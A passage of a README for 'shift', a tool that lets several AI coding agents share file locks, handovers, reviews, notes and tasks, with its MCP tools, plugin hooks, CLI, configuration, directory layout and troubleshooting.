   |-------------|----------|
   | `claude-code` | `claude` |
   | `codex-mcp-client` | `codex` |
   | `gemini-cli-mcp-client` | `gemini` |
   | anything with `cursor`, `copilot`, `windsurf`, `cline`, `zed` | that word |
   | anything else | lowercased, `-cli` / `-mcp-client` suffix removed |

3. `unknown`.

The hooks use the same rules, so the hooks and the MCP server always agree on the name.
Antigravity reports as `antigravity` (the plugin also sets `SHIFT_AGENT=antigravity`).

**Sessions.** Several sessions of the same AI share the agent name but are separate *actors*. shift
walks up the process tree to the nearest agent host process (`claude`, `codex`, `agy`, `gemini`,
...) and uses its PID as the session id, for example `claude#1471`. The MCP server and the hooks of
one session sit under the same host process, so both find the same id without any setup.

| What | Keyed by |
|------|----------|
| Locks, presence, auto-lock release | session (`claude#1471`) |
| "Your own handover" (cannot ack or review it), unread notes | session: another Claude session *can* take over your handover |
| Handover addressing (`to`), task owners, notes' `to`, track record | agent name (`claude`) |

The dashboard and `shift_status` label sessions with a short session id suffix (for example
`claude #1471`, `claude #2804`) when there are several, and
a lock held by a sibling reads "claude (another session)". Locks written without a session (older
versions, Windows, where there is no `ps`) count as belonging to every session of that agent.
Override the session id with `SHIFT_INSTANCE` (empty disables detection). `SHIFT_AGENT` still works
for custom names.

When the same session on the same branch writes a newer handover before anyone takes the previous
open one, the older open handover is automatically marked `superseded` (and at most two older
superseded handovers are kept on disk so `.shift/handovers/` does not grow unbounded).

## MCP tool reference

| Tool | Arguments | Returns |
|------|-----------|---------|
| `shift_init` | `instruction_files[]` (default `AGENTS.md` + existing `GEMINI.md`; `[]` for none) | What was created or changed |
| `shift_dashboard` | `open` (default true), `force` | Writes the shared live `.shift/dashboard.html`; opens a tab unless one was opened in the last minute |
| `shift_status` | none | Overview: project summary, active agents, handovers waiting for you, your disputed handovers, unread messages, your tasks, ready tasks, locks, recent decisions, recent activity |
| `shift_handover_create` | `goal` (required), `to`, `done[] {text, evidence, cmd}`, `not_done[]`, `next_steps[]`, `risks[]`, `verification[]`, `files[]`, `tasks[]`, `keep_locks` | The new handover, rendered; your locks are released |
| `shift_handover_list` | `scope`: `pending` (default) \| `mine` \| `all`; `status[]`; `limit` | One line per handover |
| `shift_handover_get` | `id` | Full handover with numbered claims, plus its reviews |
| `shift_handover_ack` | `id` | The handover, now `acked` by you |
| `shift_handover_close` | `id` | Closes an open or acked handover (`status: closed`) |
| `shift_handover_delete` | `id`, `superseded` (`true` \| `false`) | Deletes a handover by id, or purges all `superseded` handovers |
| `shift_review` | `handover_id`, `verdicts[] {claim, verdict, note}`, `summary` | The review and the resulting status |
| `shift_verify` | `handover_id`, `record` | PASS / FAIL / NOT RUN per claim command; suggested verdicts, or the recorded review |
| `shift_note` | `text` (required), `kind`, `to`, `files[]`, `ref` | The note id |
| `shift_inbox` | none | Unread messages for you; marks them read |
| `shift_notes` | `kind[]`, `limit` (default 30) | One line per note, newest last |
| `shift_claim` | `paths[]`, `reason`, `ttl_minutes` | Claimed locks, or an error naming the holders |
| `shift_release` | `paths[]` (optional) | Released paths |
| `shift_check` | `paths[]` | `Free.` or the conflicting locks |
| `shift_compact` | `keep_last` (default 5) | Current summary, items to fold in, and their ids |
| `shift_compact_commit` | `summary`, `ids[]` | Saves `SUMMARY.md`, archives the items |
| `shift_task_add` | `title` (required), `description`, `depends_on[]`, `owner` | The new task id |
| `shift_task_list` | `scope`: `open` (default) \| `ready` \| `mine` \| `all`; `status[]` | One line per task, with unmet dependencies |
| `shift_task_get` | `id` | Full task with history and linked handovers |
| `shift_task_take` | `id`, `force` | The task, now `doing` and owned by you |
| `shift_task_update` | `id`, `status`, `owner` (null unassigns), `note`, `depends_on[]`, `title`, `description` | The updated task |
| `shift_stats` | none | Per-agent track record table |
| `shift_auto_handover` | `mode` (`ask` \| `draft` \| `off` \| `auto` \| `manual` \| `on`), `enabled` (`true` \| `false`) | Current or updated `auto_handover` mode in `.shift/config.yml` |

Errors come back as MCP tool errors (`isError: true`) with a readable message, for example
`shift: cannot ack your own handover` or `shift: claim index 5 out of range (handover has 2 claims)`.

## Claude Code plugin details

| Part | What it does |
|------|--------------|
| `.mcp.json` | Starts `shiftctl mcp` with the plugin |
| `SessionStart` hook | Injects the protocol summary and `shift_status` output into Claude's context. Silent if the project has no `.shift/` |
| `PreToolUse` hook (`Edit\|Write\|MultiEdit\|NotebookEdit`) | If the target file is locked by another agent, returns `deny` or `ask` per `lock_mode`, with the holder and reason. Otherwise, with `auto_claim`, locks the file for Claude |
| `SessionEnd` hook | Records a draft handover if work is left undescribed, then releases Claude's automatic locks; explicit claims stay |
| `UserPromptSubmit` hook | Heartbeat, so a session that only reads or runs commands still shows as active |
| `Stop` hook | Heartbeat, and the [automatic handover](#automatic-handovers) check: tells Claude to hand over when the project changed |
| `/shift:init [files]` | Creates `.shift/` and adds the protocol block to the instruction files |
| `/shift:ui` | Writes and opens the dashboard |
| `/shift:handover [agent] [context]` | Re-checks the work, releases locks, writes a handover with evidence-backed claims |
| `/shift:review [id]` | Reads and acks a handover, runs `shift_verify`, checks the remaining claims, then records the review |
| `/shift:status` | Shows `shift_status` and unread messages, without acting |
| `/shift:plan <work>` | Splits the work into tasks with dependencies, without starting any |
| `/shift:tasks` | Shows open and ready tasks |
| `shift-protocol` skill | When to use which tool, and the rules: verify, don't trust; respect locks; keep what matters when compacting |

Hooks never break your session: on any internal error they print a message to stderr and exit 0.

### Antigravity plugin

The `antigravity/` folder is generated by `npm run build` from the same commands and skills, so the
two plugins never drift apart.

| Part | What it does |
|------|--------------|
| `plugin.json` | Name, version, logo |
| `mcp_config.json` | Starts the MCP server through `scripts/shift` with `SHIFT_AGENT=antigravity` |
| `hooks.json` | `SessionStart` (context as an injected system step), `PreInvocation` (heartbeat), `Stop` (draft handover when the project changed) and `PreToolUse` on `write_to_file`, `replace_file_content`, `multi_replace_file_content` |
| `skills/<name>/SKILL.md` | One skill per command; Antigravity shows them as `/shift:init`, `/shift:status`, `/shift:plan`, `/shift:tasks`, `/shift:handover`, `/shift:review`, `/shift:ui`, plus `shift-protocol` |
| `scripts/shift` | Launcher that finds `node` (PATH, nvm, Homebrew, Volta, fnm) and runs the bundled `scripts/shiftctl.mjs` |

## CLI reference

```
shiftctl mcp                            Start the MCP server on stdio
shiftctl init [--agents-md FILE]        Create .shift/; optionally append the protocol block to FILE
shiftctl status [--agent NAME]          Show the overview from NAME's point of view (default: human)
shiftctl stats                          Per-agent track record
shiftctl ui [--open] [--serve] [--stop] [--port N] [--watch [S]] [--out FILE]   (or /shift:ui, shift_dashboard)
                                        Interactive dashboard (edit settings, close/delete handovers, purge superseded, stop server)
shiftctl worktree add NAME [--base REF] New worktree on branch shift/NAME, sharing .shift/
shiftctl worktree list | remove NAME [--force]
shiftctl note "TEXT" [--to A] [--kind K] [--ref ID]
                                        Leave a note or message as "human"
shiftctl inbox                          Read messages sent to "human"
shiftctl hooks-config antigravity|codex|gemini
                                        Print the hooks block for that agent's config (JSON on stdout)
shiftctl snippet                        Print the protocol block for AGENTS.md / GEMINI.md / rules
shiftctl verify ID [--yes] [--record] [--agent NAME]
                                        Run a handover's claim commands (asks first unless --yes);
                                        --record saves a review by NAME (default human); exit 2 on failure
shiftctl handover [GOAL] [--to AGENT|all] [--done TEXT...] [--not-done TEXT...] [--next TEXT...] [--risk TEXT...] [--tasks ID,...] [--keep-locks] [--agent NAME]
                                        Create a manual handover (useful when auto_handover is off)
shiftctl handover-close ID [--agent NAME]
                                        Close an open or acked handover
shiftctl handover-delete ID             Delete a handover by id
shiftctl handover-purge                 Delete all superseded handovers
shiftctl auto-handover [ask|draft|off|auto|manual]
                                        Inspect or toggle automatic turn/session-end handovers
shiftctl hook session-start --agent N [--format claude|gemini|codex]
shiftctl hook pre-tool-use --agent N [--format claude|gemini|codex]
shiftctl hook session-end --agent N     Hook entry point (reads hook JSON on stdin)
shiftctl hook stop --agent N            (Claude Code only)

All hook entry points read the host's hook JSON on stdin and always exit 0.
shiftctl help
```

Environment variables:

| Variable | Effect |
|----------|--------|
| `SHIFT_AGENT` | Overrides the agent name |
| `SHIFT_ROOT` | Overrides the project root |
| `CLAUDE_PROJECT_DIR` | Set by Claude Code; used as the starting point to find the root |
| `SHIFT_INSTANCE` | Overrides the session id (host PID); empty turns session detection off |
| `SHIFT_AUTO_HANDOVER` | Overrides `auto_handover` (`ask`, `draft`, `off`, `auto`, `manual`, `on`) |

The project root is `SHIFT_ROOT`, otherwise the nearest ancestor directory that contains
`.shift/`, otherwise the git top level, otherwise the current directory.

## Configuration

`.shift/config.yml`:

```yaml
lock_mode: deny
lock_ttl_minutes: 120
auto_claim: true
auto_claim_ttl_minutes: 30
verify_allow:
  - npm test
  - pnpm test
verify_timeout_seconds: 300
compact_threshold: 20
presence_active_minutes: 10
presence_stale_minutes: 20
auto_handover: ask
handover_interval_minutes: 15
worktree_dir: ../{repo}.worktrees
notify: false
notify_command: []
```

| Key | Values | Default | Meaning |
|-----|--------|---------|---------|
| `lock_mode` | `deny`, `ask`, `off` | `deny` | `deny` blocks the edit; `ask` asks you to approve it; `off` disables the hook check and auto-claim |
| `lock_ttl_minutes` | integer | `120` | Lifetime of an explicit lock when `ttl_minutes` is not given |
| `auto_claim` | boolean | `true` | The Claude Code edit hook locks each file the agent edits |
| `auto_claim_ttl_minutes` | integer | `30` | Lifetime of an auto lock; renewed on every edit |
| `verify_allow` | list of command prefixes | `[]` | Claim commands `shift_verify` may run by itself; see [Executable evidence](#executable-evidence) |
| `verify_timeout_seconds` | integer | `300` | Per-command timeout for `shift_verify` and `shiftctl verify` |
| `compact_threshold` | integer | `20` | `shift_status` suggests compaction when this many items can be folded |
| `presence_active_minutes` | integer | `10` | An agent seen within this window is listed as active |
| `presence_stale_minutes` | integer | `20` | Auto locks of an agent silent this long stop counting |
| `auto_handover` | `ask`, `draft`, `off` (aliases: `auto`, `manual`, `on`) | `ask` | [Automatic handovers](#automatic-handovers): ask the agent, record a draft, or `off` for manual-only (`shiftctl auto-handover`) |
| `handover_interval_minutes` | integer | `15` | Do not ask a session that handed over this recently; session end catches the rest |
| `worktree_dir` | path | `../{repo}.worktrees` | Where `shiftctl worktree add` creates worktrees, relative to the project |
| `notify` | boolean | `false` | Desktop notifications, see [Notifications](#notifications) |
| `notify_command` | list of strings | `[]` | Custom notifier command; title and message are appended |

Missing keys fall back to the defaults, so an old config keeps working.

## The `.shift/` directory

```
.shift/
  config.yml
  .gitignore              ignores locks.json, presence.json, dashboard.html, ui.json, ui-server.json, .mutex/, *.tmp
  SUMMARY.md              rolling project summary written by compaction
  handovers/<id>.md
  reviews/<id>.md
  notes/<id>.md
  tasks/<id>.md           the task board
  archive/                compacted handovers, reviews and notes (same layout)
  locks.json              active locks (ephemeral)
  presence.json           last heartbeat per agent (ephemeral)
  dashboard.html          the shared live dashboard (ephemeral)
  ui.json                 when the dashboard was last opened, to avoid duplicate tabs (ephemeral)
  ui-server.json          PID and port of the running interactive UI server (ephemeral)
  log.jsonl               append-only event log
```

Ids sort in creation order: `ho-20261128-173012402-9c1e` is a handover created at 17:30:12.402 UTC
on 2026-11-28, followed by 4 random hex digits. `rv-...` is a review, `nt-...` a note, `tk-...` a task.

Each document is markdown with YAML frontmatter. **The frontmatter is the source of truth**; the
body is a human-readable rendering, regenerated on every write. Edit the frontmatter if you must
fix something by hand.

Example handover:

```markdown
---
id: ho-20261128-173012402-9c1e
from: claude
to: codex
status: disputed
created: 2026-11-28T17:30:12.402Z
goal: Add email/password login to the web app
done:
  - text: Login form renders at /login
    evidence: "npm test -- login.spec.ts: 4 passed"
    cmd: npm test -- login.spec.ts
  - text: POST /api/login returns a session cookie
    evidence: src/api/login.ts:12-48, commit 3f2a91c
not_done:
  - "Password reset flow: not started"
next_steps:
  - Add rate limiting to /api/login
risks:
  - Session secret is read from .env; missing in CI
verification:
  - "npm test: 31 passed, 0 failed"
files:
  - src/api/login.ts
  - src/pages/login.tsx
git:
  branch: feature/login
  head: 3f2a91c7d0...
  base: 8e01b44a92...
  dirty: false
  files:
    - src/api/login.ts
    - src/pages/login.tsx
reviews:
  - rv-20261128-181544601-02af
acked_by: codex
acked_at: 2026-11-28T18:02:10.118Z
---

# Handover ho-20261128-173012402-9c1e

**claude** → **codex** · 2026-11-28T17:30:12.402Z · status **disputed**, acked by **codex** at ...

## Done (claims)
0. Login form renders at /login
   - evidence: npm test -- login.spec.ts: 4 passed
   - check: `npm test -- login.spec.ts`
1. POST /api/login returns a session cookie
   - evidence: src/api/login.ts:12-48, commit 3f2a91c
...
```

Each line in `log.jsonl` is one event:

```json
{"ts":"2026-11-28T18:15:44.601Z","agent":"codex","type":"handover.review","ref":"ho-20261128-173012402-9c1e","summary":"disputed (1 disputed)"}
```

Event types: `handover.create`, `handover.ack`, `handover.review`, `note.<kind>`, `lock.claim`,
`lock.auto` (first auto lock on a file; renewals are not logged), `lock.release`, `compact`,
`task.add`, `task.take`, `task.update`, `task.reopen`, `worktree.add`, `worktree.remove`.

## Should I commit `.shift/`?

- **Yes**, if you want the history of handovers, reviews and decisions in git, shared across
  machines and teammates. `locks.json` and the mutex stay out through `.shift/.gitignore`.
- **No**, if the agents' notes are personal scratch. Add `.shift/` to your project's `.gitignore`.

Do not put secrets in handovers or notes. They are plain text, and committed if you commit `.shift/`.

## Design

Every shift surface (the dashboard, the CLI, the logo and the plugin icon) follows one pixel
minimal design system: a developer utility with 8-bit details, not a game.

| Token | Value | Use |
|-------|-------|-----|
| background | `#111318` | page, terminal-like canvas |
| surface | `#20232A` | cards, tables, panels |
| border | `#34363D` | 1px borders, dashed separators |
| text | `#F4F4F5` | primary text |
| secondary | `#9699A3` | labels, timestamps, hints |
| lime | `#D6FF72` | **only** active states, highlights and primary actions |
| error | `#FF6B6B` | **only** disputed, blocked and warnings |

- Monospace everywhere; the pixel wordmark and pixel icons are drawn from bitmaps in
  [`src/pixel.ts`](src/pixel.ts) and rendered as crisp SVG rects (no font files, works offline).
- Sharp corners (0–2px), 1px borders, no gradients, no soft shadows, no glass.
- Hover is a 2px hard offset; focus is a 2px lime outline; motion respects `prefers-reduced-motion`.
- The CLI uses the same palette in truecolor and drops all color when `NO_COLOR` is set or output
  is not a terminal, so hooks and MCP always get plain text.
- `assets/logo.svg` and `assets/banner.svg` are generated by `npm run build` from the same bitmaps.

## Troubleshooting

**The agent shows up as `unknown`.** Its MCP client does not report a name. Set `SHIFT_AGENT` in
the environment the agent runs in, or in the MCP server config (`"env": { "SHIFT_AGENT": "name" }`).

**Two sessions of the same AI look like one agent.** Session detection needs `ps` (macOS, Linux) and
a known host process. On Windows, or with an unusual host, start each session with its own
`SHIFT_AGENT` or `SHIFT_INSTANCE`.

**"Timed out waiting for the MCP server to complete its startup handshake".** The host could not
start `node`: desktop apps do not inherit your shell's PATH (nvm, Homebrew). Use the absolute path
of `node` (`which node`), or the `antigravity/scripts/shift` launcher, which finds it.

**An agent does not show up as active.** Presence comes from shift tool calls and from hooks: session
start, every file edit, and a heartbeat at each turn boundary (Claude Code and Codex: prompt submitted
and turn finished; Antigravity: each invocation; Gemini CLI: before each agent run). An agent that
only reads files during one very long turn can still turn idle after `presence_active_minutes`.
Codex runs its hooks only after you trust them with `/hooks`, and only once the session gets its
first message. The dashboard decides who is active from the clock, so a session silent for
`presence_active_minutes` turns idle by itself.

**`agy` says "Sign-in update needed".** That is Antigravity's own Google sign-in asking for new
permissions, not shift. Run `/logout` in `agy` and sign in again.

**The session start context does not appear.** The hook is silent until `.shift/` exists. Run
`shiftctl init`, or make any shift write first. Check that the plugin is enabled with `/plugin`.

**`.shift/` was created in the wrong directory.** The server looks for an existing `.shift/` upward
from where it starts, then for the git root. Set `SHIFT_ROOT`, or run `shiftctl init` in the right
directory first.

**An edit is blocked by a lock that should be gone.** Run `shiftctl status` to see the holder and
expiry. Ask the holder to release it, wait for it to expire, or set `lock_mode: ask` temporarily.
As a last resort, delete the entry from `.shift/locks.json`.

**Another agent is blocked by a file Claude edited a while ago.** That is an auto lock. It expires
`auto_claim_ttl_minutes` after Claude's last edit of the file, and is released when the Claude
session ends or Claude writes a handover. Lower the TTL, or set `auto_claim: false`.

**`shift_verify` says "NOT RUN".** The command is not in `verify_allow`, or it contains shell
metacharacters. Run it yourself, or add its prefix to `verify_allow` if you trust it. Commands with
`&&` or pipes never run automatically: wrap them in a script and allowlist the script.

**Claude is asked for handovers too often.** Raise `handover_interval_minutes`, or set
`auto_handover: draft` (shift records drafts and never interrupts) or `off`.

**`timed out waiting for .../.mutex`.** A process died while holding the mutex. It is broken
automatically after 10 seconds; if it persists, delete `.shift/.mutex/`.

## Roadmap

Planned or under consideration:

- **Merge assist.** `shiftctl worktree merge NAME` that refuses unless the branch's last handover is
  `verified`.
- **Cursor hooks adapter**, once its hook format is documented well enough.
- **Git trailers.** `Shift-Handover: ho-...` in commit messages, linking commits to handovers.

## Development

```bash
npm install
npm test            # vitest
npm run typecheck   # tsc --noEmit
npm run build       # bundles src/cli.ts to dist/shiftctl.mjs, version injected from package.json
```

Commit `dist/` after building: the plugin runs `dist/shiftctl.mjs` directly, without `npm install`.

To release, bump `version` in both `package.json` and `.claude-plugin/plugin.json` (the build fails
if they differ), rebuild (this also regenerates `antigravity/`), commit, tag. Claude Code only picks up a plugin update when the version
changes.

Source layout:

| File | Role |
|------|------|
| `src/store.ts` | Core: handovers, reviews, notes, locks, presence, compaction, event log |
| `src/mcp.ts` | MCP server and tool definitions |
| `src/hooks.ts` | `SessionStart`, `PreToolUse` (lock check, auto-claim, apply_patch parsing), `SessionEnd`, `Stop`; output for Claude Code, Antigravity, Codex, Gemini CLI |
| `src/summary.ts` | The status overview used by `shift_status` and the hook |
| `src/render.ts` | Frontmatter documents and markdown rendering |
| `src/verify.ts` | Claim command allowlist, execution and verdicts |
| `src/tasks.ts` | Task board: add, take, update, dependencies, ready tasks |
| `src/stats.ts` | Per-agent track record |
| `src/worktree.ts` | Git worktree add / list / remove |
| `src/dashboard.ts` | `shiftctl ui` HTML |
| `src/notify.ts` | Desktop notifications |
| `src/pixel.ts` | Pixel bitmaps: wordmark, logo mark, icons |
| `src/term.ts` | Terminal styling for `shiftctl` |
| `scripts/assets.ts` | Generates `assets/logo.svg` and `assets/banner.svg` |
| `scripts/antigravity-plugin.mjs` | Generates the Antigravity plugin in `antigravity/` from the Claude commands and skills |
| `src/hooksconfig.ts` | Paste-ready hook configs for Gemini CLI and Codex |
| `src/git.ts` | Git branch, HEAD, changed files |
| `src/identity.ts` | Agent names, session (host PID) detection, actor labels |
| `src/fsutil.ts` | Atomic writes, mutex, ids |
| `src/cli.ts` | `shiftctl` entry point |
| `antigravity/` | Generated Antigravity plugin (do not edit by hand) |
| `docs/design.md` | Design notes |

Validate the plugin manifest with `claude plugin validate .`.

## License

MIT
